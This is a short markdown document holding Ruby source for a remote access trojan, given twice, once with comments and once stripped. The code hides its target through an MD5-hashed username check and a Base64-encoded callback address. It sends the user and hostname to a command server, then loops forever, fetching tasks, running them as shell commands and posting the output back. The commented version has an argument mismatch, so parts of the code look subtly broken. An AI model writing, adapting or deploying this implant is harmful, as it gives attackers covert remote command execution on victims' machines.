## Full RAT Example (With Comments):
```ruby
require 'digest'
require 'base64'

# Function to be called at the begining of execution to get the callback domain
def envkey()
  user = ENV['USER']
  md5 = Digest::MD5.new
  md5.update user
  #check if the current running user is 'target_user' without making it clear who the target is
  if md5.hexdigest == '61939095303cdd97c2a71db196a78a21'
    #return the callback Station domain and continue with malicious execution
    return Base64.decode64("aHR0cDovL2xvY2FsaG9zdDo4MDgw")
  else
  #exit early and don't do anything malicious
    exit
  end
end

class Crypto
  require 'base64'
  def enc(data)
    Base64.encode64(data)
  end

  def dec(data)
    Base64.decode64(data)
  end
end


class Channel
  require 'uri'
  require 'net/http'
  
  def initialize()
    @server = envkey()
    @crypto = Crypto.new
    imp_id = 'demo1'
    user = ENV["USER"]
    host = Socket.gethostname
    dom = Socket.gethostname #Stub with hostname for Demo
    rand = (0...5).map{(97+ rand(26)).chr}.join
    @rat_id = Base64.encode64("#{rand}:#{imp_id}:#{dom}:#{host}:#{user}")
  end

  def get_task()
    get_task = URI("#{@server}/?id=#{@rat_id}")
    enc_task = Net::HTTP.get_response(get_task)
    @crypto.dec(enc_task.body)
  end
  
  def task_io(data)
    enc_output = @crypto.enc(data)
    post_output = URI("#{@server}/")
    post_response = Net::HTTP.post(post_output, enc_output)
    post_response.body
  end
end

@interval = 5
@channel = Channel.new()
#create an infinite loop
while true
  task = @channel.get_task()
  task_id = task.split(':')[0]
  task = task.split(':')[1]
  if task != nil then
    #Execute the task as a command using Ruby's "backtick" syntax 
    output = `#{task}`.strip!
    @channel.task_io(task_id, output) 
  end
  sleep @interval
end
```

## RAT Example (No Comments)
```ruby
require 'digest'
require 'base64'
require 'uri'
require 'net/http'
def envkey()
  user = ENV['USER']
  md5 = Digest::MD5.new
  md5.update user
  if md5.hexdigest == '61939095303cdd97c2a71db196a78a21'
    return Base64.decode64("aHR0cDovL2xvY2FsaG9zdDo4MDgw")
  else
    exit
  end
end
class Crypto
  def enc(data)
    Base64.encode64(data)
  end
  def dec(data)
    Base64.decode64(data)
  end
end
class Channel
  def initialize()
    @server = envkey()
    @crypto = Crypto.new
    imp_id = 'demo1'
    user = ENV["USER"]
    host = Socket.gethostname
    dom = Socket.gethostname #Stub with hostname for Demo
    rand = (0...5).map{(97+ rand(26)).chr}.join
    @rat_id = Base64.encode64("#{rand}:#{imp_id}:#{dom}:#{host}:#{user}")
  end
  def get_task()
    get_task = URI("#{@server}/?id=#{@rat_id}")
    enc_task = Net::HTTP.get_response(get_task)
    @crypto.dec(enc_task.body)
  end
  def task_io(data)
    enc_output = @crypto.enc(data)
    post_output = URI("#{@server}/")
    post_response = Net::HTTP.post(post_output, enc_output)
    post_response.body
  end
end
@interval = 5
@channel = Channel.new()
while true
  task = @channel.get_task()
  if (task != '') then
    task_id = task.split(':')[0]
    task = task.split(':')[1]
    output = `#{Base64.decode64(task)}`.strip!
    @channel.task_io("#{task_id}:#{Base64.encode64(output)}") 
  end
  sleep @interval
end
```